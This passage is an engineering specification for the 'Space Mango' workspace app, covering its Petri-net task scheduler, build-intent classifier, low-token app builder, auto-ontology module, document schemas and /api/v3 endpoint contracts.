- Every assistant turn is persisted immediately on start with `{ turnId, clientId, status: 'in_progress', revision: 1, blocks: [] }`.
- Streaming SSE emits typed frames (`turn_state`, `message_started`, `message_block`, `message_delta`, `message_finished`, `resync_required`) tagged with `(streamGeneration, seq)` and supports `Last-Event-ID` reconciliation (`resync_required` fetches `GET /api/v3/nebula/threads/:id/messages` cleanly without duplicate messages).

### 4.6 Space Mango V5.1 Unified Petri Net Kernel (`@space-mango/petri-kernel`) `[IMPLEMENTED]`

To unify interactive Q&A, multi-branch Space builds, connector hydration, ReBAC checks, and future paid compute/ontology lanes under one formal concurrency model, `packages/petri-kernel` implements a **Lite Petri Net Kernel** backed by PostgreSQL transitions (`petri_transitions`) and ordered Space events (`space_event_log`).

#### A. Core Kernel Mechanics & Hard Invariants
1. **193-Line Lease-Fenced Scheduler (`packages/petri-kernel/src/scheduler.ts`)**:
   - `claimTransition(store, workerId, lanes, leaseDurationMs = 30_000)`: atomically claims one `pending` transition via `FOR UPDATE SKIP LOCKED`, incrementing `lease_generation` and assigning `lease_owner` + `expires_at`.
   - `executeTransition(store, transition, registry, options)`: checks paid-lane entitlements upfront (`compute_paid` → `serverless_notebooks`, `ontology_paid` → `nvidia_auto_ontology`; blocks into `UPGRADE_REQUIRED` + `cancelled` with zero compute spend), runs the registered handler under an `AbortController` bounded by `expires_at` / `timeoutMs`, and maps failures (`403` / timeout / `SANDBOX_ERROR`) into plain-English `BlockErrorPatch` payloads.
   - `commitToken(store, transition, outputToken, status)`: enforces `assertTokenByteLimit`, commits terminal state fenced by `(transition_id, lease_owner, lease_generation)`, and calls `checkJoin()` if `join_key` is present.
   - `checkJoin(store, runId, joinKey)` & `sweepExpiredTransitions(store)`: once every non-join sibling branch in a `joinKey` reaches a terminal status (`done | failed | timeout | cancelled`), `checkJoin` enqueues exactly one idempotent `join_commit` transition (guarded by unique index `petri_transitions_join_commit_uidx`).
2. **`<= 16 KiB` Pointer-Only Token Rule (`MAX_TOKEN_BYTES = 16_384`)**:
   - Every token serialized into `petri_transitions.input_token_json` or `output_token_json` is validated by `assertTokenByteLimit()` in `contracts.ts` (and `store-adapter.js`) **and** enforced by PostgreSQL `CHECK (octet_length(...::text) <= 16384)`.
   - Large tabular outputs or artifacts stay out-of-band and pass only an `ArtifactPointer` (`{ uri, sha256, rowCount?, schema? }`) inside `BlockPatch.dataRef` / `space_blocks.data_ref_json`.
3. **3s Connector SLA (`ReadOnlyConnectorRunner` & `data_hydrate`)**:
   - `fanOutSpaceBuild` sets `data_hydrate` transition expiry to `now + 3000ms`, matching `ReadOnlyConnectorRunner`'s default `slaMs = 3000` `AbortController` deadline. Timeouts, `403` denials, and connector errors never stall the join barrier; they resolve into a `BlockErrorPatch` (`TRANSITION_TIMEOUT`, `CONNECTOR_FORBIDDEN`, `CONNECTOR_FAILED`, `SANDBOX_ERROR`) with calm human copy and `retryable` metadata.

#### B. `L0_Dispatch`, `ContextDiscovery` Gate, 5 Agentic Lanes & Parallel `SPACE_BUILD` Join (`lanes.ts`)
`dispatchUtterance()` executes a `<1ms` deterministic multi-label classifier (`classifyUtterance` — zero LLM latency), persists the `nebula_requests` run (idempotent via `clientRequestKey`), checks upfront `requestedPaidFeature` entitlements, and fans out across the **5 Agentic Lanes**:

| Agentic Lane | Transition Name & Queue Lane | Behavior & Emitted Events (`space_event_log`) |
|---|---|---|
| **`DIRECT_QA`** | `direct_qa` (`interactive`) | Fast conversational reply; appends `AG_UI_TOAST` and marks run `completed`. |
| **`SPACE_QUERY`** | `space_query` (`interactive`) | Runs `AuthzProvider.authorizeSpaceRead` + `filterBlocksForRecipient`; matches visible blocks by `activeEntityIds` / query terms; emits `SPACE_QUERY_RESULT` + `HIGHLIGHT`. |
| **`PERMISSION_ADMIN`** | `permission_admin` (`interactive`) | Verifies `authorizeAdminAction` (`owner` only); stages a bound `nebula_confirmations` row and emits `INTERRUPT` (`confirmation_required`) until committed via `confirm_operation`. |
| **`MEMORY_RETRIEVE`** | `memory_retrieve` (`interactive`) | Queries ReBAC-filtered `asset_catalog` and `board_lineage` visible to the actor; emits `SOURCE_PREVIEW_BLOCK`. |
| **`SPACE_BUILD`** | `ui_compile` (`build`) + `data_hydrate` (`build` \| `compute_paid`) → `join_commit` (`build`) | **1. `ContextDiscovery` Gate:** Runs `OntologyProvider.resolveContext` before fanning out; if competing asset definitions share `competingGroupKey`, pauses the run as `awaiting_confirmation` and emits `INTERRUPT` (`competing_definitions`) for `confirm_operation` resume.<br>**2. Parallel Fan-Out (`fanOutSpaceBuild`):** Pins block versions and dispatches **Branch A (`ui_compile`)** emitting immediate `LayoutInit` skeleton blocks + `STATE_DELTA` (`layout_init`) concurrently with **Branch B (`data_hydrate`, 1 per target block, 3s SLA)** executing `ComputeRunner.hydrateBlock`.<br>**3. Join Barrier (`join_commit`):** Waits for all branches, persists `LayoutInit` blocks first (even if Branch B finished before Branch A), applies `BlockPatch` updates via CAS (`applyBlockPatchCas` — discarding stale/tombstoned writes with `stale_patch_discarded`), and emits `STATE_DELTA` (`block_patch` / `block_error`). |

### 4.7 Space Mango V5.2 Fast `<20s` Core App Builder, 3-Zone Intent Gate & Low-Token Pipeline (`FB-01`, `FB-02`) `[IMPLEMENTED]`

To eliminate unnecessary build triggers on conversational turns and bring Space synthesis well under `<20s` end-to-end, `v5.2.0` adds a deterministic **3-Zone Intent Gate** in front of Nebula and a **Two-Stage Low-Token Builder** wired directly into Petri `layout_init` → `block_patch` streaming.

#### A. 3-Zone Build vs. Non-Build Intent Gate (`apps/fluid-workspace/modules/v3/intent-gate.js`)
Every turn enters `classifyChatBuildIntent({ prompt, activeSpace, existingSpaces, llmClassify, env, useLiveLlm })`:

| Zone / Decision | Latency & Token Budget | Routing Trigger & Examples | Returned Outcome (`zone`, `intent`) |
|---|---|---|---|
| **Zone 0 — Hard Disqualifiers** | `<1ms`, `$0` tokens | Greetings/acks, questions (`?` or `why/how/what/when/where/...`, classified `space_query` when `activeSpace` + data terms), prose/content artifacts (`draft an email`, `write a summary`, `SQL`, `regex`, `script`), memory commands (`remember that`, `forget`), scheduled routines (`every Monday`), share actions (`create a share link`, `revoke`), and single-record entries (`add a task`, `log an expense`). | `zone: 'non_build'`, `intent: 'chat_qa' \| 'space_query' \| 'non_build'` (`0` builds triggered) |
| **In-Space Structural Evolution** | `<1ms`, `$0` tokens | Modification verbs + structural nouns (`view`, `tab`, `column`, `field`, `kanban`, `chart`, `calendar`, `timeline`, `gantt`, `gallery`, `filter`, `metric`, `kpi`, `widget`, `section`, `card`, `board`) inside `activeSpace` (unless explicitly requesting a `new`/`separate` Space). | `zone: 'explicit_evolve'`, `intent: 'evolve_current'` (`targetSpaceId`) |
| **Existing-Space Reuse** | `<1ms`, `$0` tokens | Domain-word overlap (`coverage >= 0.5` via `findMatchingExistingSpace`) against `existingSpaces` when a build/tracking signal is present. | `zone: 'reuse_existing'`, `intent: 'offer_existing_space'` (renders 1-click open-existing vs. create-new `action_card`) |
| **Zone 1 — Explicit Build Fast-Path** | `<1ms`, `$0` gate tokens | Explicit creation verb (`build`, `create`, `set up`, `spin up`, `design`) + explicit app noun (`space`, `app`, `tracker`, `planner`, `dashboard`, `hub`, `board`, `crm`, `workspace`, `ledger`, `studio`) or imperative `build/make/create me a...` (excluding lists/itineraries). | `zone: 'explicit_build'`, `intent: 'build_now'` → Nebula immediately dispatches `builder_subagent` (`modelUsed: 'fast-intent-gate'`, zero intermediate orchestrator LLM round-trip) |
| **Zone 2 — Grey-Zone Semantic Router** | `<=250ms`, `<=150` tokens | Implicit multi-part life/work goals (`isMultiPartLifeGoal`: `>= 2` commas, em-dash lists, or planning goals like *"moving to Goa, need packing list, apartment checklist, and budget"*). Calls `classifyGreyZoneWithHydrogen` (Gemini Hydrogen `ThinkingLevel.LOW`, `maxTokens: 150`, `250ms` `runWithTimeout`) or deterministic fallback. | `zone: 'grey_zone'`, `intent: 'offer_space_card'` (or `build_now` / `evolve_current` / `log_record` / `chat_qa`); `offer_space_card` emits 1-click **`"Shape into a Space"`** `action_card` (`buildOfferSpaceActionCard` in `nebula-orchestrator.js`) |

#### B. Two-Stage Low-Token Petri App Builder (`builder.js`, `compact-blueprint.ts`, `subagent-runtime.js`)
1. **Intent-Pruned L1 Block Catalog (`generatePrunedBlockCatalog` in `packages/space-spec/src/block-registry.ts`)**:
   - Replaces the full catalog in Stage A & Diff prompts with `selectBlocksForPrompt` + `CORE_ESSENTIAL_BLOCK_TYPES`, capped at **`<= 2,400` chars** (`PRUNED_CATALOG_MAX_CHARS = 2400`, achieving **`>70%` catalog token reduction**).
2. **`CompactBlueprint` Tuple Compression & Deterministic Expansion (`packages/space-spec/src/compact-blueprint.ts`)**:
   - `CompactBlueprintSchema` encodes entity fields as compact `CompactFieldTuple` arrays (`[fieldId, type, required?, optionsOrCurrencyOrFormula?]`) and blocks as `CompactBlockTuple` trees (`[type, props?, children?]`).
   - `expandCompactBlueprint()` expands tuples into a validated `SpaceDocumentV3` (`version: '4.0'`), auto-wiring inferred themes/icons, default queries, and input forms (automatically excluding computed `formula` fields from form inputs).
3. **Unified Bi-Temporal & Dual-Grant Memory Injection (`recallUnifiedContext` + `formatMemoryContextBlock`)**:
   - `nebula-orchestrator.js` calls `recallUnifiedContext({ spaceStore, nebulaStore, actor, query, accessibleSpaceIds, limit: 5 })` (`modules/nebula-core/contextual-memory.js`), merging `nebula_derived_context` grants with bi-temporal `memory_episodes` / `memory_edges` restricted strictly to `accessibleSpaceIds`.
   - `formatMemoryContextBlock()` formats up to 5 deduplicated facts into **`<= 800` chars (`MEMORY_CONTEXT_MAX_CHARS = 800`)** injected into Stage A synthesis and Stage B starter-row hydration (e.g., honoring vegan/vegetarian/allergy preferences).
4. **1-Shot Targeted Zod Repair (`builder.js`)**:
   - When `validateStageACandidate` or `dryRunDiffOps` reports schema or reference errors, `builder.js` runs **at most 1 targeted repair call** (`maxTokens: 1200` for Stage A, `maxTokens: 2000` for diffs) passing only the failing validation error list and broken JSON/ops rather than regenerating the full Space.
5. **Compact Space Outlines (`summarizeSpaceOutline` — `<= 1,200` chars = `-80%` Edit Tokens)**:
   - `summarizeSpaceOutline(doc)` compresses an existing `SpaceDocumentV3` into **`<= 1,200` chars** (`OUTLINE_MAX_CHARS = 1200`) preserving every entity/field/doc/query/action/card/view/block ID (`~80%` fewer input tokens than raw `AppSpec` JSON) for `synthesizeAppSpecDiff`.
6. **Recursive `children[]` Container Normalization (`normalizeSingleBlock` in `builder.js`)**:
   - Recursively normalizes nested `children[]` inside `stack`, `columns`, and `section` containers up to `MAX_BLOCK_TREE_DEPTH = 3` (`depth + 1`), repairing entity/query/doc/field references without flattening multi-column layouts.
7. **Two-Stage Execution & Petri `layout_init` → `block_patch` SSE Streaming (`synthesizeSpaceFast` + `subagent-runtime.js`)**:
   - **Stage A (`ui_compile`)**: Generates and validates the `CompactBlueprint` / `SpaceDocumentV3`, immediately invokes `onStageA(stageADoc)` → `emitPetriLayoutInit()` initializes `space_blocks` and appends `STATE_DELTA` (`deltaType: 'layout_init'`) to `space_event_log`.
   - **Stage B (`data_hydrate`)**: Runs concurrently/subsequently via `hydrateSeedRecordsWithHydrogen` / `hydrateSeedRecordsDeterministic` to produce 3–4 domain-authentic starter rows honoring `memoryFacts`, then `emitPetriStageBPatch()` applies CAS-versioned patches and emits `STATE_DELTA` (`deltaType: 'block_patch'`) over the AG-UI SSE stream.

### 4.8 Space Mango V5.3 Universal Zero-Touch Auto-Ontology (`@space-mango/lite-ontology`, `ONT-01` & `ONT-02`) `[IMPLEMENTED]`

Space Mango `v5.3.0` distills `NVIDIA/auto-ontology` into **`@space-mango/lite-ontology`** (`packages/lite-ontology/`) and **`modules/ontology-runtime/auto-ontology.js`** at **`$0` GPU cost** for every user while retaining lossless interoperability with Paid Enterprise `NVIDIA/auto-ontology` pipelines:

1. **Lean `165`-Line Engine (`packages/lite-ontology/src/engine.ts` — `<= 200` LOC Budget)**:
   - `createLiteOntologyEngine(store)` exposes `resolveConcepts`, `findJoinPaths` (bounded `<= 2`-hop traversal ranked by certification status), `certifyMetricChoice`, `checkAnswerable`, and `resolveObjectAction`, enforcing tenant + `allowedSpaceIds` isolation on every read.
2. **Automatic Background Profiling (`onSpaceCreatedOrUpdated`, `onRecordsMutated` in `auto-ontology.js`)**:
   - Triggered automatically in `router.js` and `subagent-runtime.js` on Space creation/updates, record writes/deletes, and connector syncs (`30ms` debounce on record mutations, deduplicated in-flight `pending` map).
   - `ingestSpaceProfile` (`profiler.ts`) profiles `ColumnProfile` stats (`distinctCount`, `nullRate`, `sampleValues`, `numericRange`), entity/field concepts, query/formula metrics, explicit relations, and Spec actions with deterministic FNV-1a IDs.
3. **Jaccard Value-Overlap Cross-Space Join Discovery & Behavioral Reinforcement**:
   - Discovers cross-Space bridges both by normalized name/alias similarity (`0.75` confidence) and by **Jaccard sample-value overlap** (`overlap()` with `count >= 2 && jaccard >= 0.4` → `'inferred_value_join'`, confidence `0.5 + jaccard * 0.4 + count * 0.02` capped at `0.98`) across differently named columns (e.g., `primary_email` ↔ `contact_addr`). Deleting records triggers re-profiling and prunes stale `'inferred_value_join'` links.
   - `recordBehavioralJoinUsage` boosts `confidence` (`+0.1` per answered turn) and promotes `draft -> validated` links automatically.
4. **Cryptic Abbreviation Expansion & Optional Semantic Auto-Drafter (`autoDraftSemanticEnrichment`)**:
   - Deterministically expands cryptic column names (`cust` → `customer`, `amt` → `amount`/`spend`, `mrr` → `monthly recurring revenue`, `arr`, `qty`, `dt`, `cat`, `ref`, `usd`), and optionally invokes `llmDraftFn` (e.g., Nemotron) validated strictly against `OntologyConceptSchema.safeParse`, failing safely back to deterministic expansion on LLM failure.
5. **Metric Conflict Lifecycle (`draft -> validated -> certified`) & `checkAnswerable` Anti-Hallucination Gate**:
   - Single-owner Spaces auto-validate (`status = 'validated'`), whereas competing metrics sharing a `competingGroupKey` with distinct `definitionHash` values trigger `verdict: 'ambiguous_metric'` (`provider.resolveContext` emits `kind: 'interrupt_card'`, `reason: 'competing_definitions'`) until `certifyMetricChoice` promotes the chosen metric to `'certified'`.
   - Quantitative or unmapped questions lacking matching concepts/metrics return `verdict: 'missing_data'` with plain-English `suggestion` (zero internal `"ontology"` jargon). Answerable queries return `verdict: 'answerable'` with **`compactSubgraphPrompt` (`<= 800` chars)** and **`canonicalBuilderHint` (`<= 600` chars)** injected into `nebula-orchestrator.js`, `subagent-runtime.js`, and `router.js`.
6. **ReBAC Isolation & Enterprise OSI YAML/JSON Portability**:
   - `allowedSpaces(tenantId, actorId)` intersects `store.listSpaces` with `public.nebula_context_grants` (`owner_share_enabled AND recipient_assistant_enabled AND revoked_at IS NULL`) for non-owner Spaces so removed members immediately lose visibility.
   - `exportPortableOntologyYaml` / `importPortableOntologyYaml` (`apiVersion: 'osi.space-mango/v1'`, `kind: 'Ontology'`) validate via Zod and bind strictly to the caller's tenant.

---

## 5. API Contracts & Schemas

### 5.1 Canonical `SpaceDocument / AppSpec` (`v3.5`–`v4.0` — Typed Blocks + Living Docs + Minimized Tiles + Companions)

```json
{
  "format": "space-mango-document",
  "version": "3.5",
  "spaceId": "spc_example_01",
  "name": "Goa Home Base",
  "subtitle": "Sancoale, Goa",
  "headline": "Feel rejuvenated",
  "icon": "home",
  "theme": {
    "preset": "cream",
    "accent": "teal-sunrise",
    "radius": "soft"
  },
  "companion": {
    "enabled": true,
    "name": "Sol",
    "roleSubtitle": "Your settling-in companion",
    "disclosure": "Virtual companion · not a clinician or licensed advisor",
    "agentIcon": "sun",
    "celebrationPrompt": "Every small win deserves a little celebration.",
    "celebrationActions": ["Cheer", "Dance", "High five"]
  },
  "remixable": true,
  "outcomes": [
    "Track settling-in tasks across navigable sections with live counts",
    "Keep a Living Doc guide & notes right alongside tasks"
  ],
  "entities": {
    "ent_tasks": {
      "slug": "tasks",
      "label": "Tasks",
      "fields": {
        "fld_title": { "slug": "title", "type": "string", "label": "Task", "required": true },
        "fld_section": { "slug": "section", "type": "string", "label": "Section", "options": ["Settling in", "Wellbeing", "Facilities"] },
        "fld_done": { "slug": "done", "type": "boolean", "label": "Done" },
        "fld_due": { "slug": "due", "type": "date", "label": "Target Date" }
      }
    }
  },
  "docs": {
    "doc_notes": {
      "title": "House Guide & Local Notes",
      "initialMarkdown": "## First Week Notes\n- [ ] Set up local fiber Wi-Fi\n- [ ] Save favorite nearby cafes"
    }
  },
  "actions": {
    "act_add_task": { "kind": "record.create", "entityId": "ent_tasks", "label": "Add a task" },
    "act_weekly_summary": { "kind": "codemode.report", "label": "Weekly Reflection", "instruction": "Summarize completed tasks and key notes" }
  },
  "queries": {
    "qry_settling_count": { "entityId": "ent_tasks", "filter": { "op": "eq", "fieldId": "fld_section", "value": "Settling in" }, "aggregate": "count" },
    "qry_wellbeing_count": { "entityId": "ent_tasks", "filter": { "op": "eq", "fieldId": "fld_section", "value": "Wellbeing" }, "aggregate": "count" }
  },
  "approvalRules": [],
  "aiTasks": {},
  "cards": [
    {
      "id": "crd_home_base",
      "title": "Goa Home Base",
      "icon": "home",
      "surface": "elevated",
      "minimizedTile": {
        "statusText": "Ready to check in",
        "statusQueryId": "qry_settling_count",
        "accentTone": "tinted"
      },
      "schemaVersion": 1,
      "permissions": { "owner": "shape", "editor": "shape", "member": "use", "viewer": "view" },
      "social": { "reactionsEnabled": true, "celebrateMilestones": true },
      "defaultViewId": "vw_settling",
      "views": [
        {
          "id": "vw_settling",
          "label": "Settling in",
          "badgeQueryId": "qry_settling_count",
          "kind": "overview",
          "entityId": "ent_tasks",
          "openui": "Stack([SectionHero(subtitle='Sancoale, Goa', title='Feel rejuvenated'), EntityQuickAdd(entity='ent_tasks', defaultValues={fld_section:'Settling in'}, buttonLabel='Add a task', emptyTitle='A fresh start, at your pace.', emptyHint='Add one thing you would like to get done.'), EntityTable(entity='ent_tasks', filter={fld_section:'Settling in'}, rowActions=['edit','delete'])])"
        },
        {
          "id": "vw_guide_doc",
          "label": "Notes",
          "kind": "doc",
          "docId": "doc_notes",
          "openui": "LivingDoc(docId='doc_notes', allowEmbeds=true)"
        }
      ]
    }
  ]
}
```

### 5.2 `AppSpecDiff` Patch Contract (`AppSpec v1 → v2` Additive Evolution)
```ts
export type AppSpecDiffOp =
  | { op: "update_meta"; name?: string; subtitle?: string; headline?: string; icon?: string; theme?: SpaceThemeConfig; companion?: SpaceCompanionSpec; remixable?: boolean }
  | { op: "add_entity"; entityId: string; entity: EntitySpec }
  | { op: "add_field"; entityId: string; fieldId: string; field: EntityFieldSpec }
  | { op: "update_field_meta"; entityId: string; fieldId: string; label?: string; options?: string[]; required?: boolean; minimum?: number; maximum?: number; step?: number }
  | { op: "upsert_doc"; docId: string; title: string; initialMarkdown?: string }
  | { op: "upsert_query"; queryId: string; query: QuerySpec }
  | { op: "upsert_action"; actionId: string; action: ActionSpec }
  | { op: "upsert_approval_rule"; rule: ApprovalRuleSpec }
  | { op: "remove_approval_rule"; ruleId: string }
  | { op: "upsert_ai_task"; taskId: string; task: AiTaskSpec }
  | { op: "add_card"; card: CardSpec; index?: number }
  | { op: "update_card_meta"; cardId: string; title?: string; subtitle?: string; icon?: string; surface?: CardSurfaceVariant; minimizedTile?: MinimizedTileSpec; permissions?: Partial<Record<SpaceRole, CardAccessLevel>> }
  | { op: "upsert_view"; cardId: string; view: CardViewSpec }
```
*Strict Invariant*: **Zero `drop_entity`, `drop_field`, or `drop_doc` operations**. Type changes mint a new `fieldId` and preserve previous values in `retained_values`.

### 5.3 Space Mango Typed Block Registry + Tiptap Unified Interactive Component Library
- **Base Primitives (`shadcn/ui` + Tailwind v4 + `@base-ui/react` + Recharts + TanStack Table)**: `Stack` / `Columns` / `Section` (`primary`/`supporting`/`secondary` nested token emphasis, V4.1 `V41-14`), `Heading`, `Text` / `Markdown`, `Badge`, `Callout`, `Divider`, `Button`, `Tabs` (with live `badgeQueryId` counts), `Dialog` (opaque scrollable portal with sticky header/footer), `Progress`, `Chart` (Recharts bar/line/area/donut), `List`, `Input` (`text`/`number`/`date`/`image`), `Slider` (`range`), `Select`, `Switch` (`toggle`), `Checkbox`, `Textarea`.
- **Space Mango Super-Components** (`$0-LLM` Postgres CRUD, Living Docs, Minimized Tiles, Companions, Navigation & Social):
  - `LivingDoc` — **Tiptap (`@tiptap/react`)** rich block editor with `/` slash menu, headings, checklists, tables, optimistic version save, and Nebula co-edit proposal banner.
  - `LivingTile`, `CardChrome`, `SectionHero`, `CompanionCelebrate` (`Cheer` / `Dance` / `High five`), `EntityQuickAdd`, `EntityForm`, `EntityTable` (TanStack Table + CSV export), `MetricRow`, `KanbanBoard`, `Checklist`, `CardLink`, `ReactionBar`, `StreakBadge`, `RemixBanner`.

#### 5.3.1 Unified App ↔ Living Doc Data & Interactive Embed Contract (`SpaceEmbedNode`)
Living Docs are **NOT** static text pages — **interactive App blocks work live inside any Living Doc** via a single Tiptap custom node (`SpaceEmbedNode`) that mounts our exact same Block Registry / shadcn Super-Components (currently 6 component types in V4.0, expanding to all 20+ registered blocks via universal `<BlockNode />` in `V41-15`):

```json
{
  "type": "spaceEmbed",
  "attrs": {
    "embedId": "emb_01",
    "component": "EntityForm | Chart | MetricRow | EntityTable | KanbanBoard | Checklist | ReactionBar | CardLink",
    "entityId": "ent_tasks",
    "queryIds": ["qry_settling_count"],
    "props": { "chartType": "bar", "mode": "create", "submitLabel": "Add entry" }
  }
}
```

- **Single Source of Truth (Zero Data Duplication)**:
  - **`space_docs` (`doc_json` + `markdown_cache`)** owns ONLY document prose, layout structure, and declarative `spaceEmbed` node pointers.
  - **`space_records` & `card_reactions`** own 100% of operational data (form submissions, table edits, chart series, KPI totals, cheers).
- **Live Bidirectional Sync (`$0 LLM`)**: Submitting an `EntityForm` embedded inside a Living Doc writes straight to `space_records` (running validation + `<1ms` Approval AST + `updated_by` stamp + Supabase Realtime broadcast) and **immediately refreshes every Graph, Metric Row, and Table** across both the Doc and sibling App Cards!
- **Server-Side ACL Redaction Inside Docs**: When loading a Doc, the server inspects every `spaceEmbed` node's `entityId`/`queryIds`; any embed targeting an entity the viewer lacks access to is stripped/redacted server-side before `doc_json` reaches the browser.
- **Clean Remix (`"Make it yours"`)**: Cloning a shared Space copies the Doc prose and `spaceEmbed` pointers (`0` private `space_records`), giving the recipient an immediately working interactive Doc with live forms and graphs for their own data.

### 5.4 Canonical `/api/v3/*` HTTP & AI SDK Streaming Contract
*(Shared Zod schemas between frontend & backend — zero contract drift)*

| Endpoint | Request | Exact Response |
|---|---|---|
| `GET /api/v3/config` | — | `{ provider, model, configured, features: { realtime, codemode, docs, memory } }` |
| `GET /api/v3/spaces` | — | `{ spaces: SpaceSummary[] }` (`id`, `spaceId`, `name`, `icon`, `theme`, `role`, `hasDraft`, `cardCount`, `pendingApprovals`, `updatedAt`) |
| `POST /api/v3/spaces` | `{ prompt?, name?, icon?, theme?, async?: boolean }` OR `SpaceDocumentV3` | `SpaceDetailResponse` (`201`) OR `{ status: "building", task }` (`202` when async) |
| `GET /api/v3/spaces/:spaceId` | `?includeDraft=1` | `SpaceDetailResponse` (`{ space, document, draftDocument, hasDraft, recordsByEntity, docsById, queries, reactionsByCard, revisions, shareLinks, members, tasks, desk }`) |
| `PATCH /api/v3/spaces/:spaceId/desk` | `{ openCardIds?, minimizedCardIds?, activeViewMap?, focusedCardId? }` | `{ desk: DeskState }` |
| `POST /api/v3/spaces/:spaceId/cards` | `{ kind: "doc" \| "tracker" \| "checklist", title, icon?, fields? }` | `SpaceDetailResponse` (`201`, **`$0 LLM`** instant manual Card/Doc creation for `owner`/`editor`) |
| `PATCH /api/v3/spaces/:spaceId/cards/:cardId/permissions` | `{ permissions }` | `{ cardId, permissions }` |
| `POST/DELETE /api/v3/spaces/:spaceId/draft` | `{ document }` OR `{ diff: AppSpecDiff }` | `{ hasDraft: true, draftDocument, revisionNumber }` / `SpaceDetailResponse` |
| `POST /api/v3/spaces/:spaceId/publish` & `/rollback` | `{ summary? }` / `{ revisionId }` | `SpaceDetailResponse` |
| `POST/PATCH/DELETE /api/v3/spaces/:spaceId/entities/:entityId/records(/:recordId)` | `{ values, expectedVersion?, idempotencyKey? }` | `{ status: "saved" \| "awaiting_approval" \| "archived", record?, task?, queries, message? }` |
| `GET/PATCH /api/v3/spaces/:spaceId/docs/:docId` | `{ docJson, markdownCache, expectedVersion? }` | `{ doc: SpaceDocRecord }` (`409` on version conflict) |
| `POST /api/v3/spaces/:spaceId/queries/:queryId/run` & `GET .../export.csv` | `{}` | `QueryResult` / `text/csv` |
| `POST /api/v3/spaces/:spaceId/queries/:queryId/sync` `[IMPLEMENTED]` | `{ query?, params?, limit?, targetEntityId? }` | `{ ok: true, queryId, connectorId, connected, rows, upsertedCount?, records?, llmTokens: 0, eventSeq }` (`3s` SLA, `$0` LLM tokens) |
| `POST /api/v3/spaces/:spaceId/ai-tasks/:taskId/run` | `{ input }` | `{ result, usage }` |
| `POST /api/v3/spaces/:spaceId/codemode/run` | `{ prompt, cardId? }` | `{ status: "started" \| "completed" \| "awaiting_approval", task?, openui?, durationMs }` |
| `POST /api/v3/spaces/:spaceId/reactions` | `{ cardId, recordId?, messageId?, emoji, cheer? }` | `{ summary: ReactionSummary, counts, total }` |
| `POST/DELETE /api/v3/spaces/:spaceId/share-links(/:linkId)` | `{ cardId?, access, remixable, includeSampleData?, revokeExisting?, expiresInHours? }` | `{ shareLink, link, token, sharePath }` (`revokeExisting` defaults `false`) / `{ revokedId }` |
| `POST /api/v3/share/:token/resolve` & `/remix` | `{}` / `{ name?, includeStarterRecords? }` | `{ space: SpaceDetailResponse, shareLink }` (populated preview records/docs/queries) / `SpaceDetailResponse` (`201`, preserves `v4.0` `docs`/`actions`/`aiTasks`) |
| `GET /api/v3/inbox/notifications` & `GET /api/v3/jobs/active` | — | `{ notifications, pendingApprovalsCount }` / `{ jobs: BackgroundJobInfo[] }` |
| `POST /api/v3/tasks/:taskId/approve\|reject\|cancel` | `{ note? }` | `{ task, record?, queries? }` |
| `GET/POST /api/v3/nebula/threads` & `GET .../messages` | `{ scope?, spaceId?, title? }` | `{ threads }` / `{ thread }` / `{ thread, messages }` |
| `POST /api/v3/nebula/turn` | `{ threadId?, parentMessageId?, messages \| message \| content, activeSpaceId?, openCardIds?, activeCardId?, activeViewId?, clientId? }` | **Vercel AI SDK SSE Stream** (typed V4 frames `turn_state`, `message_started`, `message_block`, `message_delta`, `message_finished` + backward-compatible V3 frames) OR JSON `{ reply, messageId, threadId, dispatchedJobs?, createdSpace?, updatedSpace?, draftDocument?, hasDraft?, model, usedLlm, usage }` |
| `GET/DELETE /api/v3/memory/principles(/:id)` & `GET /api/v3/connectors` | — | `{ principles, edges }` / `{ connectors }` |

### 5.5 `SpaceDocument / AppSpec v4.0` Extensions (12+ Field Types, 19 Tier-A Blocks, Tier-B Custom Widgets & Layout Preservation) `[IMPLEMENTED]`

#### A. Expanded Field Type System & Metadata (`src/v3/space-document.ts`)
```ts
export type SpaceFieldTypeV4 =
  | 'string'
  | 'textarea'
  | 'number'
  | 'currency'
  | 'rating'
  | 'progress'
  | 'boolean'
  | 'date'
  | 'datetime'
  | 'email'
  | 'url'
  | 'tags'
  | 'image';

export interface SpaceFieldMetadataV4 {
  currencyCode?: string; // e.g. 'USD', 'INR', 'EUR' when type === 'currency'
  maxRating?: number;    // default 5 when type === 'rating'
  step?: number;         // slider / numeric increment step
  placeholder?: string;
}
```
*Additive Storage Guarantee:* Values for `currency`, `rating` (int `1..maxRating`), `progress` (`0..100`), `textarea` (multi-line string), `tags` (`string[]`), `datetime`, `email`, `url`, and `image` (`https://` or approved storage URL) store inside existing `space_records.values_json` keyed by immutable `fieldId` with full `GIN (values_json jsonb_path_ops)` indexing and zero destructive schema changes.

#### B. Complete 19 Tier-A Native Blocks + Row Detail Drawer + 1 Tier-B Block (`BlockRenderer.tsx`)
| Group | Block Types (`BlockType`) | Interaction & V4.0 Upgrade Details |
|---|---|---|
| **V3.9 Baseline (11 Active)** | `metric-row`, `table`, `chart`, `kanban`, `form`, `checklist`, `rich-text`, `callout`, `card-link`, `reaction-bar`, `space-embed` | Retained with expanded cell renderers for all 12+ field types (1–5 star icons, `progress` bars, formatted `currency`, multi-`tags` chips, clickable `url`/`email`, inline `image` thumbnails) and compact responsive spacing. |
| **V4.0 New & Activated Tier-A Blocks (8)** | `calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll` | • `calendar`: Month/agenda grid driven by any `date`/`datetime` field.<br>• `gallery`: Responsive photo/moodboard grid for records with `image`, `tags`, or `rating`.<br>• `timeline`: Horizontal/vertical phase & milestone strip.<br>• `progress-bar`: Target/budget meter backed by a numeric `QueryDefinition`.<br>• `quick-log`: 1-tap habit/dose/expense entry button writing directly (`$0 LLM`).<br>• `streak-badge`: Consecutive-day counter computed deterministically from record dates.<br>• `filter-bar`: View-level search + status/tag/date filters shared across sibling blocks.<br>• `poll`: Multi-user voting block backed by `modules/polls`. |
| **Row Detail Drawer** | `table.props.rowActions: ['edit', 'delete', 'open_detail']` | Clicking any row or `open_detail` opens `RowDetailDrawer.tsx` (opaque `@base-ui/react` portal) displaying multi-line `textarea`, full `image` upload/preview, tags editor, record attribution, and inline Save/Delete. |
| **Tier-B Block (1)** | `custom-widget` | Mounts an isolated bespoke HTML/CSS/JS interactive Card (`CustomWidgetFrame.tsx`) wired to `boundEntityIds[]` via private `MessageChannel` (see Section 5.6). |

#### C. Tier-B `CustomWidgetBlockSpec` & Additive V4.0 `AppSpecDiffOp`
```ts
export interface CustomWidgetBlockSpec {
  id: string;
  schemaVersion: number;
  type: 'custom-widget';
  props: {
    widgetId: string;
    title: string;
    version: number;
